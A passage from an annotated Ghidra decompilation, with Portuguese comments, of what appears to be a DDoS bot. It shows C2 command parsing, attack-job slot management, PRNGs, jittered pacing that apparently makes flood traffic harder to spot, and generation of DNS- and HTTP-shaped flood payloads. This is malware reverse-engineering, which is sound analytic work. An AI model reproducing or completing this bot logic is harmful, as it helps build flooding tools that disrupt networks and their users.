    *(undefined8 *)(&g_running_job_started_at_base + slot_offset) = 0;
    *(undefined2 *)(&g_running_job_duration_base + slot_offset) = 0;
    (&g_running_job_command_id_base)[slot_offset] = 0;
    (&g_running_job_active_base)[slot_offset] = 0;
    *(undefined4 *)(&g_running_job_identifier_base + slot_offset) = 0;
    *(undefined4 *)(&DAT_00528e38 + slot_offset) = 0;
    *(undefined2 *)(&DAT_00528e3c + slot_offset) = 0;
  }
  return;
}






/* =====================================================================
 * 0x004004c9 — ghidra_overlap_artifact_004004c9
 * Confiança: UNRESOLVED
 * Provável função falsa começando um byte após 0x004004c8.
 *
 * Corpo preservado da exportação original; somente identificadores
 * e comentários foram adicionados.
 * ===================================================================== */

void ghidra_overlap_artifact_004004c9(uint slot_index)

{
  long slot_offset;
  
  if ((slot_index < 5) && (slot_offset = (long)(int)slot_index * 0x20, (&g_running_job_active_base)[slot_offset] != '\0')) {
    if (0 < *(int *)(&g_running_job_pid_base + slot_offset)) {
      FUN_004138bc(*(int *)(&g_running_job_pid_base + slot_offset),9);
      FUN_0040ed8f(-*(int *)(&g_running_job_pid_base + slot_offset),0,0);
    }
    *(undefined4 *)(&g_running_job_pid_base + slot_offset) = 0;
    *(undefined8 *)(&g_running_job_started_at_base + slot_offset) = 0;
    *(undefined2 *)(&g_running_job_duration_base + slot_offset) = 0;
    (&g_running_job_command_id_base)[slot_offset] = 0;
    (&g_running_job_active_base)[slot_offset] = 0;
    *(undefined4 *)(&g_running_job_identifier_base + slot_offset) = 0;
    *(undefined4 *)(&DAT_00528e38 + slot_offset) = 0;
    *(undefined2 *)(&DAT_00528e3c + slot_offset) = 0;
  }
  return;
}






/* =====================================================================
 * 0x00400547 — terminate_job_by_identifier
 * Confiança: CONFIRMED
 * Procura um job ativo pelo identificador.
 *
 * Corpo preservado da exportação original; somente identificadores
 * e comentários foram adicionados.
 * ===================================================================== */

void terminate_job_by_identifier(char *requested_identifier)

{
  int comparison_result;
  int slot_index;
  undefined *slot_identifier;
  long slot_offset;
  undefined8 decompiler_extra_argument_artifact;
  
  if ((requested_identifier != (char *)0x0) && (*requested_identifier != '\0')) {
    slot_index = 0;
    slot_offset = 0;
    slot_identifier = &g_running_job_identifier_base;
    do {
      if ((&g_running_job_active_base)[slot_offset] != '\0') {
        comparison_result = FUN_0041314c(slot_identifier,requested_identifier);
        if (comparison_result == 0) {
          terminate_running_job_slot(slot_index,decompiler_extra_argument_artifact);
          return;
        }
      }
      slot_index = slot_index + 1;
      slot_identifier = slot_identifier + 0x20;
      slot_offset = slot_offset + 0x20;
    } while (slot_index != 5);
  }
  return;
}






/* =====================================================================
 * 0x004005a7 — terminate_all_running_jobs
 * Confiança: CONFIRMED
 * Percorre e encerra todas as cinco entradas.
 *
 * Corpo preservado da exportação original; somente identificadores
 * e comentários foram adicionados.
 * ===================================================================== */

void terminate_all_running_jobs(void)

{
  int slot_index;
  long slot_offset;
  
  slot_offset = 0;
  slot_index = 0;
  do {
    if ((&g_running_job_active_base)[slot_offset] != '\0') {
      terminate_running_job_slot(slot_index);
    }
    slot_index = slot_index + 1;
    slot_offset = slot_offset + 0x20;
  } while (slot_index != 5);
  return;
}






/* =====================================================================
 * 0x004005d0 — get_option_u16
 * Confiança: CONFIRMED
 * Busca opção e converte valor decimal limitado a 16 bits.
 *
 * Corpo preservado da exportação original; somente identificadores
 * e comentários foram adicionados.
 * ===================================================================== */

ulong get_option_u16(char *option_cursor,uint option_count,char wanted_option_id,ulong default_value)

{
  ulong parsed_value;
  ulong selected_value;
  int option_index;
  char *parse_end;
  
  option_index = 0;
  selected_value = default_value & 0xffffffff;
  if (option_cursor != (char *)0x0) {
    for (; default_value = selected_value, option_index < (int)(option_count & 0xff); option_index = option_index + 1) {
      if ((((*option_cursor == wanted_option_id) && (*(long *)(option_cursor + 8) != 0)) &&
          (parsed_value = FUN_00414ebc(*(long *)(option_cursor + 8),&parse_end,10),
          ((byte)~(byte)(parsed_value >> 0x38) >> 7 & *parse_end == '\0') != 0)) && ((long)parsed_value < 0x10000))
      {
        selected_value = parsed_value & 0xffffffff;
      }
      option_cursor = option_cursor + 0x10;
    }
  }
  return default_value & 0xffff;
}






/* =====================================================================
 * 0x00400657 — get_option_u16_duplicate
 * Confiança: CONFIRMED
 * Segunda cópia da rotina de opção numérica de 16 bits.
 *
 * Corpo preservado da exportação original; somente identificadores
 * e comentários foram adicionados.
 * ===================================================================== */

ulong get_option_u16_duplicate(char *option_cursor,uint option_count,char wanted_option_id,ulong default_value)

{
  ulong parsed_value;
  ulong selected_value;
  int option_index;
  char *parse_end;
  
  option_index = 0;
  selected_value = default_value & 0xffffffff;
  if (option_cursor != (char *)0x0) {
    for (; default_value = selected_value, option_index < (int)(option_count & 0xff); option_index = option_index + 1) {
      if ((((*option_cursor == wanted_option_id) && (*(long *)(option_cursor + 8) != 0)) &&
          (parsed_value = FUN_00414ebc(*(long *)(option_cursor + 8),&parse_end,10),
          ((byte)~(byte)(parsed_value >> 0x38) >> 7 & *parse_end == '\0') != 0)) && ((long)parsed_value < 0x10000))
      {
        selected_value = parsed_value & 0xffffffff;
      }
      option_cursor = option_cursor + 0x10;
    }
  }
  return default_value & 0xffff;
}






/* =====================================================================
 * 0x004006de — get_option_ipv4
 * Confiança: CONFIRMED
 * Busca opção e converte endereço IPv4.
 *
 * Corpo preservado da exportação original; somente identificadores
 * e comentários foram adicionados.
 * ===================================================================== */

int get_option_ipv4(char *option_cursor,uint option_count,char wanted_option_id,int default_address)

{
  int parsed_address;
  int option_index;
  
  if (option_cursor != (char *)0x0) {
    for (option_index = 0; option_index < (int)(option_count & 0xff); option_index = option_index + 1) {
      if ((*option_cursor == wanted_option_id) && (*(long *)(option_cursor + 8) != 0)) {
        parsed_address = FUN_0041367c();
        if (parsed_address != -1) {
          default_address = parsed_address;
        }
      }
      option_cursor = option_cursor + 0x10;
    }
  }
  return default_address;
}






/* =====================================================================
 * 0x0040072f — get_option_u32
 * Confiança: CONFIRMED
 * Busca opção e converte inteiro de 32 bits.
 *
 * Corpo preservado da exportação original; somente identificadores
 * e comentários foram adicionados.
 * ===================================================================== */

undefined4 get_option_u32(char *option_cursor,uint option_count,char wanted_option_id,undefined4 default_value)

{
  undefined4 parsed_value;
  int option_index;
  char *parse_end;
  
  if (option_cursor != (char *)0x0) {
    for (option_index = 0; option_index < (int)(option_count & 0xff); option_index = option_index + 1) {
      if ((*option_cursor == wanted_option_id) && (*(long *)(option_cursor + 8) != 0)) {
        parsed_value = FUN_00414ec8(*(long *)(option_cursor + 8),&parse_end,10);
        if (*parse_end == '\0') {
          default_value = parsed_value;
        }
      }
      option_cursor = option_cursor + 0x10;
    }
  }
  return default_value;
}






/* =====================================================================
 * 0x004007a3 — xorshift128_step_secondary
 * Confiança: CONFIRMED
 * Atualiza um estado xorshift de quatro palavras.
 *
 * Corpo preservado da exportação original; somente identificadores
 * e comentários foram adicionados.
 * ===================================================================== */

void xorshift128_step_secondary(void)

{
  undefined4 previous_state_c;
  uint mixed_state_a;
  
  previous_state_c = DAT_0053b760;
  mixed_state_a = DAT_0052f600 << 0xb ^ DAT_0052f600;
  DAT_0052f600 = DAT_0053b764;
  DAT_0053b760 = DAT_00537740;
  DAT_0053b764 = previous_state_c;
  DAT_00537740 = mixed_state_a >> 8 ^ mixed_state_a ^ DAT_00537740 ^ DAT_00537740 >> 0x13;
  return;
}





// WARNING: Globals starting with '_' overlap smaller symbols at the same address


/* =====================================================================
 * 0x00400838 — cmwc4096_step
 * Confiança: CONFIRMED
 * PRNG complementary multiply-with-carry com 4096 entradas.
 *
 * Corpo preservado da exportação original; somente identificadores
 * e comentários foram adicionados.
 * ===================================================================== */

void cmwc4096_step(void)

{
  ulong product_and_carry;
  
  DAT_00520068 = (ulong)((int)DAT_00520068 + 1U & 0xfff);
  product_and_carry = (&DAT_0052f740)[DAT_00520068] * 0x495e + _DAT_00520058;
  _DAT_00520058 = product_and_carry >> 0x20;
  product_and_carry = product_and_carry + _DAT_00520058;
  if (product_and_carry < _DAT_00520058) {
    _DAT_00520058 = _DAT_00520058 + 1;
    product_and_carry = product_and_carry + 1;
  }
  (&DAT_0052f740)[DAT_00520068] = 0xfffffffe - product_and_carry;
  return;
}






/* =====================================================================
 * 0x00400898 — random_range_cmwc
 * Confiança: CONFIRMED
 * Reduz a saída do CMWC a um intervalo.
 *
 * Corpo preservado da exportação original; somente identificadores
 * e comentários foram adicionados.
 * ===================================================================== */

int random_range_cmwc(int first_bound,int second_bound)

{
  ulong random_value;
  int upper_exclusive;
  int lower_bound;
  
  upper_exclusive = second_bound + 1;
  lower_bound = first_bound;
  if (second_bound <= first_bound) {
    lower_bound = second_bound + 1;
    upper_exclusive = first_bound;
  }
  random_value = cmwc4096_step();
  return lower_bound + (int)(random_value % (ulong)(long)(upper_exclusive - lower_bound));
}






/* =====================================================================
 * 0x004008cc — random_signed_byte
 * Confiança: CONFIRMED
 * Produz um byte pseudoaleatório assinado.
 *
 * Corpo preservado da exportação original; somente identificadores
 * e comentários foram adicionados.
 * ===================================================================== */

int random_signed_byte(void)

{
  int random_value;
  
  random_value = FUN_00414988();
  return (int)(char)((long)random_value % 0x101);
}






/* =====================================================================
 * 0x00400c0e — initialize_small_pacing_state
 * Confiança: INFERRED
 * Inicializa estado compacto de temporização.
 *
 * Corpo preservado da exportação original; somente identificadores
 * e comentários foram adicionados.
 * ===================================================================== */

void initialize_small_pacing_state(undefined4 *pacing_state)

{
  undefined8 current_time;
  
  *pacing_state = 0;
  pacing_state[1] = 0;
  pacing_state[2] = 0;
  pacing_state[3] = 0;
  pacing_state[4] = 0;
  pacing_state[5] = 0;
  current_time = FUN_00411720(0);
  *(undefined8 *)(pacing_state + 4) = current_time;
  return;
}






/* =====================================================================
 * 0x00400c28 — initialize_pacing_state
 * Confiança: CONFIRMED
 * Inicializa estrutura de pacing de 0x30 bytes.
 *
 * Corpo preservado da exportação original; somente identificadores
 * e comentários foram adicionados.
 * ===================================================================== */

void initialize_pacing_state(undefined4 *pacing_state)

{
  undefined8 current_time;
  long word_count;
  undefined4 *clear_cursor;
  
  clear_cursor = pacing_state;
  for (word_count = 0xc; word_count != 0; word_count = word_count + -1) {
    *clear_cursor = 0;
    clear_cursor = clear_cursor + 1;
  }
  current_time = FUN_00411720(0);
  *(undefined8 *)(pacing_state + 4) = current_time;
  current_time = FUN_00411720(0);
  *(undefined8 *)(pacing_state + 6) = current_time;
  current_time = FUN_00411720(0);
  *(undefined8 *)(pacing_state + 10) = current_time;
  return;
}






/* =====================================================================
 * 0x00400c59 — parse_c2_command
 * Confiança: CONFIRMED
 * Decodifica duração, alvos, opções, handler e jobs.
 *
 * Corpo preservado da exportação original; somente identificadores
 * e comentários foram adicionados.
 * ===================================================================== */

void parse_c2_command(char *packet_cursor,uint packet_length)

{
  char command_id_or_field_type;
  byte target_or_option_count;
  code *selected_handler;
  int child_pid_or_compare_result;
  char *allocated_field_value;
  long byte_offset;
  undefined8 allocated_pointer_or_time;
  ulong copy_count;
  undefined8 *handler_pointer_slot;
  char *copy_cursor;
  long active_slot_offset;
  ushort duration_seconds;
  long target_array_or_cleanup_offset;
  ushort value_length;
  uint debug_dump_index;
  long option_array;
  int loop_index_or_free_slot;
  undefined4 *active_tag_cursor;
  undefined4 cancel_identifier;
  undefined4 cancel_identifier_word_1;
  undefined2 cancel_identifier_tail;
  undefined4 job_identifier;
  undefined4 job_identifier_word_1;
  undefined2 job_identifier_tail;
  
  debug_dump_index = 0;
  copy_cursor = packet_cursor;
  while ((int)debug_dump_index < 100 && (int)debug_dump_index < (int)packet_length) {
    debug_dump_index = debug_dump_index + 1;
    FUN_00411a4c("%02x ",*copy_cursor);
    if ((debug_dump_index & 0xf) == 0) {
      FUN_00412c34(10);
    }
    copy_cursor = copy_cursor + 1;
  }
  FUN_00412c34(10);
  if (2 < packet_length) {
    command_id_or_field_type = *packet_cursor;
    if (command_id_or_field_type == '\x10') {
      target_or_option_count = packet_cursor[1];
      packet_cursor = packet_cursor + 2;
      cancel_identifier = 0;
      cancel_identifier_word_1 = 0;
      cancel_identifier_tail = 0;
      for (loop_index_or_free_slot = 0; loop_index_or_free_slot < (int)(uint)target_or_option_count; loop_index_or_free_slot = loop_index_or_free_slot + 1) {
        command_id_or_field_type = *packet_cursor;
        duration_seconds = *(ushort *)(packet_cursor + 1) >> 8 | *(ushort *)(packet_cursor + 1) << 8;
        allocated_field_value = (char *)FUN_00413b00(duration_seconds + 1);
        packet_cursor = packet_cursor + 3;
        copy_cursor = allocated_field_value;
        for (copy_count = (ulong)duration_seconds; copy_count != 0; copy_count = copy_count - 1) {
          *copy_cursor = *packet_cursor;
          packet_cursor = packet_cursor + 1;
          copy_cursor = copy_cursor + 1;
        }
        *copy_cursor = '\0';
        if (command_id_or_field_type == -0x80) {
          FUN_00413334(&cancel_identifier,allocated_field_value,9);
        }
        FUN_00414693(allocated_field_value);
      }
      if ((char)cancel_identifier != '\0') {
        loop_index_or_free_slot = 0;
        option_array = 0;
        active_tag_cursor = &g_active_command_tag_base;
        target_array_or_cleanup_offset = 0;
        do {
          if (((&g_active_command_in_use_base)[option_array] != '\0') &&
             (child_pid_or_compare_result = FUN_0041314c(active_tag_cursor,&cancel_identifier), child_pid_or_compare_result == 0)) {
            FUN_004138bc(*(undefined4 *)((long)&g_active_command_pid_base + target_array_or_cleanup_offset),9);
            FUN_0040ed8f(-*(int *)((long)&g_active_command_pid_base + target_array_or_cleanup_offset),0,0);
            (&g_active_command_in_use_base)[target_array_or_cleanup_offset] = 0;
            *active_tag_cursor = 0;
            active_tag_cursor[1] = 0;
            *(undefined2 *)(active_tag_cursor + 2) = 0;
            return;
          }
          loop_index_or_free_slot = loop_index_or_free_slot + 1;
          target_array_or_cleanup_offset = target_array_or_cleanup_offset + 0x20;
          active_tag_cursor = active_tag_cursor + 8;
          option_array = option_array + 0x20;
        } while (loop_index_or_free_slot != 5);
      }
    }
    else {
      duration_seconds = *(ushort *)(packet_cursor + 1) >> 8 | *(ushort *)(packet_cursor + 1) << 8;
      target_or_option_count = packet_cursor[3];
      if (target_or_option_count < 0xb) {
        target_array_or_cleanup_offset = FUN_00414368(target_or_option_count,8);
        for (option_array = 0; (int)option_array < (int)(uint)target_or_option_count; option_array = option_array + 1) {
          *(undefined4 *)(target_array_or_cleanup_offset + option_array * 8) = *(undefined4 *)(packet_cursor + 4);
          *(char *)(target_array_or_cleanup_offset + 4 + option_array * 8) = packet_cursor[8];
          packet_cursor = packet_cursor + 6;
        }
        target_or_option_count = packet_cursor[4];
        if (target_or_option_count < 0x41) {
          packet_cursor = packet_cursor + 5;
          byte_offset = 0;
          option_array = FUN_00414368(target_or_option_count,0x10);
          job_identifier = 0;
          job_identifier_word_1 = 0;
          job_identifier_tail = 0;
          for (loop_index_or_free_slot = 0; loop_index_or_free_slot < (int)(uint)target_or_option_count; loop_index_or_free_slot = loop_index_or_free_slot + 1) {
            copy_cursor = (char *)(byte_offset + option_array);
            *copy_cursor = *packet_cursor;
            value_length = *(ushort *)(packet_cursor + 1) >> 8 | *(ushort *)(packet_cursor + 1) << 8;
            *(ushort *)(copy_cursor + 2) = value_length;
            allocated_pointer_or_time = FUN_00413b00(value_length + 1);
            *(undefined8 *)(copy_cursor + 8) = allocated_pointer_or_time;
            copy_cursor = packet_cursor + 3;
            allocated_field_value = *(char **)(byte_offset + option_array + 8);
            for (copy_count = (ulong)*(ushort *)(byte_offset + option_array + 2); copy_count != 0; copy_count = copy_count - 1) {
              *allocated_field_value = *copy_cursor;
              copy_cursor = copy_cursor + 1;
              allocated_field_value = allocated_field_value + 1;
            }
            *(undefined1 *)(*(long *)(byte_offset + option_array + 8) + (ulong)*(ushort *)(byte_offset + option_array + 2))
                 = 0;
            copy_cursor = (char *)(byte_offset + option_array);
            value_length = *(ushort *)(copy_cursor + 2);
            if (*copy_cursor == -0x80) {
              FUN_00413334(&job_identifier,*(undefined8 *)(copy_cursor + 8),9);
            }
            byte_offset = byte_offset + 0x10;
            packet_cursor = packet_cursor + 3 + value_length;
          }
          loop_index_or_free_slot = 0;
          byte_offset = 0;
          handler_pointer_slot = &g_command_table_handler_base;
          while ((&g_command_table_id_base)[byte_offset] != command_id_or_field_type) {
            loop_index_or_free_slot = loop_index_or_free_slot + 1;
            handler_pointer_slot = handler_pointer_slot + 2;
            byte_offset = byte_offset + 0x10;
            if (loop_index_or_free_slot == 0x11) {
LAB_00400eee:
              if (target_array_or_cleanup_offset != 0) {
                FUN_00414693();
              }
              loop_index_or_free_slot = 0;
              target_array_or_cleanup_offset = 0;
              if (option_array == 0) {
                return;
              }
              for (; loop_index_or_free_slot < (int)(uint)target_or_option_count; loop_index_or_free_slot = loop_index_or_free_slot + 1) {
                if (*(long *)(option_array + 8 + target_array_or_cleanup_offset) != 0) {
                  FUN_00414693();
                }
                target_array_or_cleanup_offset = target_array_or_cleanup_offset + 0x10;
              }
LAB_0040100b:
              FUN_00414693();
              return;
            }
          }
          selected_handler = (code *)*handler_pointer_slot;
          if (selected_handler == (code *)0x0) goto LAB_00400eee;
          loop_index_or_free_slot = 0;
          active_slot_offset = 0;
          byte_offset = FUN_00411720(0);
          active_tag_cursor = &g_active_command_tag_base;
          do {
            if (((&g_active_command_in_use_base)[active_slot_offset] != '\0') &&
               ((long)(ulong)*(ushort *)((long)&g_active_command_duration_base + active_slot_offset) <=
                byte_offset - *(long *)((long)&g_active_command_started_at_base + active_slot_offset))) {
              FUN_004138bc(*(undefined4 *)((long)&g_active_command_pid_base + active_slot_offset),9);
              FUN_0040ed8f(-*(int *)((long)&g_active_command_pid_base + active_slot_offset),0,0);
              (&g_active_command_in_use_base)[active_slot_offset] = 0;
              *active_tag_cursor = 0;
              active_tag_cursor[1] = 0;
              *(undefined2 *)(active_tag_cursor + 2) = 0;
            }
            loop_index_or_free_slot = loop_index_or_free_slot + 1;
            active_tag_cursor = active_tag_cursor + 8;
            active_slot_offset = active_slot_offset + 0x20;
          } while (loop_index_or_free_slot != 5);
          loop_index_or_free_slot = 0;
          byte_offset = 0;
          do {
            if ((&g_active_command_in_use_base)[byte_offset] == '\0') {
              if (-1 < loop_index_or_free_slot) {
                child_pid_or_compare_result = FUN_0040d790();
                if (child_pid_or_compare_result < 0) {
                  return;
                }
                if (child_pid_or_compare_result != 0) {
                  target_array_or_cleanup_offset = (long)loop_index_or_free_slot;
                  option_array = target_array_or_cleanup_offset * 0x20;
                  (&g_active_command_pid_base)[target_array_or_cleanup_offset * 8] = child_pid_or_compare_result;
                  allocated_pointer_or_time = FUN_00411720(0);
                  (&g_active_command_started_at_base)[target_array_or_cleanup_offset * 4] = allocated_pointer_or_time;
                  (&g_active_command_id_base)[option_array] = command_id_or_field_type;
                  (&g_active_command_in_use_base)[option_array] = 1;
                  (&g_active_command_duration_base)[target_array_or_cleanup_offset * 0x10] = duration_seconds;
                  FUN_00413334(&g_active_command_tag_base + target_array_or_cleanup_offset * 8,&job_identifier,9);
                  *(undefined1 *)((long)&DAT_00528efc + option_array + 1) = 0;
                  return;
                }
                FUN_00411620(0,0);
                loop_index_or_free_slot = FUN_0040d790();
                allocated_pointer_or_time = 1;
                if (loop_index_or_free_slot < 0) goto LAB_004010fd;
                if (loop_index_or_free_slot != 0) goto LAB_00401102;
                FUN_004151e8(duration_seconds);
                loop_index_or_free_slot = FUN_00411038();
                if (1 < loop_index_or_free_slot) {
                  FUN_004110b0(loop_index_or_free_slot,9);
                }
                if (target_array_or_cleanup_offset != 0) {
                  FUN_00414693();
                }
                loop_index_or_free_slot = 0;
                target_array_or_cleanup_offset = 0;
                if (option_array != 0) {
                  for (; loop_index_or_free_slot < (int)(uint)target_or_option_count; loop_index_or_free_slot = loop_index_or_free_slot + 1) {
                    if (*(long *)(option_array + 8 + target_array_or_cleanup_offset) != 0) {
                      FUN_00414693();
                    }
                    target_array_or_cleanup_offset = target_array_or_cleanup_offset + 0x10;
                  }
                  FUN_00414693();
                }
                do {
                  allocated_pointer_or_time = 0;
LAB_004010fd:
                  FUN_00410ea8(allocated_pointer_or_time);
LAB_00401102:
                  (*selected_handler)();
                } while( true );
              }
              break;
            }
            loop_index_or_free_slot = loop_index_or_free_slot + 1;
            byte_offset = byte_offset + 0x20;
          } while (loop_index_or_free_slot != 5);
          if (target_array_or_cleanup_offset != 0) {
            FUN_00414693();
          }
          loop_index_or_free_slot = 0;
          target_array_or_cleanup_offset = 0;
          if (option_array == 0) {
            return;
          }
          for (; loop_index_or_free_slot < (int)(uint)target_or_option_count; loop_index_or_free_slot = loop_index_or_free_slot + 1) {
            if (*(long *)(option_array + 8 + target_array_or_cleanup_offset) != 0) {
              FUN_00414693();
            }
            target_array_or_cleanup_offset = target_array_or_cleanup_offset + 0x10;
          }
          goto LAB_0040100b;
        }
      }
    }
  }
  return;
}






/* =====================================================================
 * 0x004011ba — calculate_jittered_delay
 * Confiança: CONFIRMED
 * Calcula atraso pseudoaleatório a partir de uma taxa.
 *
 * Corpo preservado da exportação original; somente identificadores
 * e comentários foram adicionados.
 * ===================================================================== */

ulong calculate_jittered_delay(ulong requested_rate,undefined8 unused_or_call_artifact,ulong division_remainder)

{
  int base_delay;
  uint random_percent_or_delay;
  ulong quotient_or_result;
  ulong random_value;
  int delay_upper_bound;
  ulong base_delay_or_sleep_result;
  
  base_delay_or_sleep_result = 10;
  if ((int)requested_rate != 0) {
    base_delay_or_sleep_result = 1000000 / (requested_rate & 0xffffffff);
    division_remainder = 1000000 % (requested_rate & 0xffffffff);
  }
  quotient_or_result = xorshift128_step(requested_rate,unused_or_call_artifact,division_remainder);
  random_percent_or_delay = (uint)((quotient_or_result & 0xffffffff) % 100);
  base_delay = (int)base_delay_or_sleep_result;
  if (random_percent_or_delay < 0x46) {
    random_percent_or_delay = xorshift128_step();
    quotient_or_result = (ulong)random_percent_or_delay / (base_delay_or_sleep_result / 5);
    random_percent_or_delay = base_delay + (int)((ulong)random_percent_or_delay % (base_delay_or_sleep_result / 5));
  }
  else if (random_percent_or_delay < 0x55) {
    random_value = xorshift128_step();
    quotient_or_result = (random_value & 0xffffffff) / base_delay_or_sleep_result;
    random_percent_or_delay = (int)((random_value & 0xffffffff) % base_delay_or_sleep_result) + base_delay * 2;
  }
  else {
    if (random_percent_or_delay < 0x5f) {
      base_delay_or_sleep_result = xorshift128_step();
      delay_upper_bound = base_delay * 3;
      random_percent_or_delay = base_delay * 2;
    }
    else {
      base_delay_or_sleep_result = xorshift128_step();
      delay_upper_bound = base_delay * 5;
      random_percent_or_delay = base_delay * 3;
    }
    quotient_or_result = (base_delay_or_sleep_result & 0xffffffff) / (ulong)random_percent_or_delay;
    random_percent_or_delay = delay_upper_bound + (int)((base_delay_or_sleep_result & 0xffffffff) % (ulong)random_percent_or_delay);
  }
  if (random_percent_or_delay < 5) {
    return quotient_or_result;
  }
  if (random_percent_or_delay < 0xc351) {
    if (random_percent_or_delay < 0x15) {
      return quotient_or_result;
    }
  }
  else {
    random_percent_or_delay = 50000;
  }
  base_delay_or_sleep_result = FUN_004154e8(random_percent_or_delay);
  return base_delay_or_sleep_result;
}






/* =====================================================================
 * 0x00401267 — check_per_second_budget
 * Confiança: CONFIRMED
 * Controla orçamento de pacotes por segundo.
 *
 * Corpo preservado da exportação original; somente identificadores
 * e comentários foram adicionados.
 * ===================================================================== */

undefined8 check_per_second_budget(long pacing_state,int requested_rate)

{
  long current_second;
  ulong random_value;
  undefined8 budget_exhausted;
  
  current_second = FUN_00411720(0);
  if (current_second != *(long *)(pacing_state + 0x28)) {
    *(undefined4 *)(pacing_state + 0x24) = 0;
    *(long *)(pacing_state + 0x28) = current_second;
  }
  if ((requested_rate == 0) || (*(uint *)(pacing_state + 0x24) <= (uint)(requested_rate * 9) / 10)) {
    *(int *)(pacing_state + 0x24) = *(int *)(pacing_state + 0x24) + 1;
    budget_exhausted = 0;
  }
  else {
    random_value = xorshift128_step();
    FUN_004154e8((int)((random_value & 0xffffffff) % 10000) + 5000);
    budget_exhausted = 1;
  }
  return budget_exhausted;
}






/* =====================================================================
 * 0x004012ce — check_periodic_burst_pause
 * Confiança: CONFIRMED
 * Insere pausas ocasionais entre rajadas.
 *
 * Corpo preservado da exportação original; somente identificadores
 * e comentários foram adicionados.
 * ===================================================================== */

undefined8 check_periodic_burst_pause(long pacing_state)

{
  ulong random_value;
  undefined8 gate_result;
  uint burst_counter;
  
  burst_counter = *(int *)(pacing_state + 8) + 1;
  *(uint *)(pacing_state + 8) = burst_counter;
  random_value = xorshift128_step();
  gate_result = 1;
  if ((int)((random_value & 0xffffffff) % 0x3c) + 0x14U <= burst_counter) {
    random_value = xorshift128_step();
    FUN_004154e8((int)((random_value & 0xffffffff) % 8000) + 2000);
    *(undefined4 *)(pacing_state + 8) = 0;
    random_value = xorshift128_step();
    gate_result = 0;
    if ((int)((random_value & 0xffffffff) % 0xf) == 0) {
      random_value = xorshift128_step();
      FUN_004154e8((int)((random_value & 0xffffffff) % 20000) + 10000);
      gate_result = 0;
    }
  }
  return gate_result;
}






/* =====================================================================
 * 0x00401355 — apply_post_burst_pacing
 * Confiança: CONFIRMED
 * Aplica pacing de curto e longo prazo.
 *
 * Corpo preservado da exportação original; somente identificadores
 * e comentários foram adicionados.
 * ===================================================================== */

ulong apply_post_burst_pacing(long pacing_state,uint requested_rate)

{
  long last_long_pause_time;
  int jitter_half_width;
  long current_time;
  ulong base_delay_or_sleep_result;
  ulong random_value;
  ulong division_quotient;
  ulong jitter_width;
  uint delay_microseconds;
  
  current_time = FUN_00411720(0);
  last_long_pause_time = *(long *)(pacing_state + 0x18);
  base_delay_or_sleep_result = xorshift128_step();
  if ((long)(ulong)((int)((base_delay_or_sleep_result & 0xffffffff) % 0x3c) + 0x3c) <= current_time - last_long_pause_time) {
    base_delay_or_sleep_result = xorshift128_step();
    FUN_004154e8((int)((base_delay_or_sleep_result & 0xffffffff) % 150000) + 50000);
    *(long *)(pacing_state + 0x18) = current_time;
    *(undefined4 *)(pacing_state + 0x20) = 0;
  }
  delay_microseconds = *(int *)(pacing_state + 0x20) + 1;
  *(uint *)(pacing_state + 0x20) = delay_microseconds;
  base_delay_or_sleep_result = xorshift128_step();
  if ((int)((base_delay_or_sleep_result & 0xffffffff) % 0x28) + 0x1eU <= delay_microseconds) {
    base_delay_or_sleep_result = xorshift128_step();
    FUN_004154e8((int)((base_delay_or_sleep_result & 0xffffffff) % 30000) + 20000);
    *(undefined4 *)(pacing_state + 0x20) = 0;
  }
  base_delay_or_sleep_result = 10;
  if (requested_rate != 0) {
    base_delay_or_sleep_result = 1000000 / (ulong)requested_rate;
  }
  random_value = xorshift128_step();
  jitter_half_width = (int)(base_delay_or_sleep_result / 5);
  jitter_width = (ulong)(uint)(jitter_half_width * 2);
  division_quotient = (random_value & 0xffffffff) / jitter_width;
  delay_microseconds = (int)base_delay_or_sleep_result + ((int)((random_value & 0xffffffff) % jitter_width) - jitter_half_width);
  if (delay_microseconds < 5) {
    return division_quotient;
  }
  if (delay_microseconds < 0x4e21) {
    if (delay_microseconds < 0xb) {
      return division_quotient;
    }
  }
  else {
    delay_microseconds = 20000;
  }
  base_delay_or_sleep_result = FUN_004154e8(delay_microseconds);
  return base_delay_or_sleep_result;
}






/* =====================================================================
 * 0x004098bb — build_protocol_shaped_payload
 * Confiança: CONFIRMED
 * Gera buffers aleatórios ou com formatos reconhecíveis.
 *
 * Corpo preservado da exportação original; somente identificadores
 * e comentários foram adicionados.
 * ===================================================================== */

ulong build_protocol_shaped_payload(undefined1 *output_buffer,ulong output_capacity)

{
  undefined1 random_byte;
  uint random_value;
  ulong random_quotient;
  ulong payload_case_or_temporary;
  long copy_index;
  ulong output_index_or_length;
  undefined4 *source_words;
  char *source_text;
  undefined1 *zero_cursor;
  undefined8 *copy_destination;
  char *output_cursor;
  undefined8 http_path_table [4];
  
  output_index_or_length = 0;
  random_value = xorshift128_step();
  zero_cursor = output_buffer;
  for (payload_case_or_temporary = output_capacity; payload_case_or_temporary != 0; payload_case_or_temporary = payload_case_or_temporary - 1) {
    *zero_cursor = 0;
    zero_cursor = zero_cursor + 1;
  }
  payload_case_or_temporary = (ulong)random_value % 10;
  random_quotient = (ulong)random_value / 10;
  switch(payload_case_or_temporary) {
  case 0:
    if (0xb < output_capacity) {
      random_byte = xorshift128_step();
      *output_buffer = random_byte;
      payload_case_or_temporary = xorshift128_step();
      output_buffer[2] = 1;
      output_buffer[1] = (char)payload_case_or_temporary;
      output_buffer[3] = 0;
      output_buffer[4] = 0;
      output_buffer[5] = 1;
      output_buffer[6] = 0;
      output_buffer[7] = 0;
      output_buffer[8] = 0;
      output_buffer[9] = 0;
      output_buffer[10] = 0;
      output_buffer[0xb] = 0;
      for (output_index_or_length = 0xc; output_index_or_length != output_capacity; output_index_or_length = output_index_or_length + 1) {
        random_quotient = xorshift128_step();
        payload_case_or_temporary = (random_quotient & 0xffffffff) / 0x1a;
        output_buffer[output_index_or_length] = (char)((random_quotient & 0xffffffff) % 0x1a) + 'a';
      }
    }
    break;
  case 1:
    if (0x27 < output_capacity) {
      source_words = &DAT_0041da80;
      copy_destination = http_path_table;
      for (copy_index = 8; copy_index != 0; copy_index = copy_index + -1) {
        *(undefined4 *)copy_destination = *source_words;
        source_words = source_words + 1;
        copy_destination = (undefined8 *)((long)copy_destination + 4);
      }
      random_value = xorshift128_step();
      payload_case_or_temporary = FUN_00411b7c(output_buffer,output_capacity,"GET %s HTTP/1.1\r\nHost: example.com\r\n\r\n",
                           http_path_table[random_value & 3]);
      return payload_case_or_temporary;
    }
    break;
  case 2:
    if (0x2f < output_capacity) {
      *output_buffer = 0x1b;
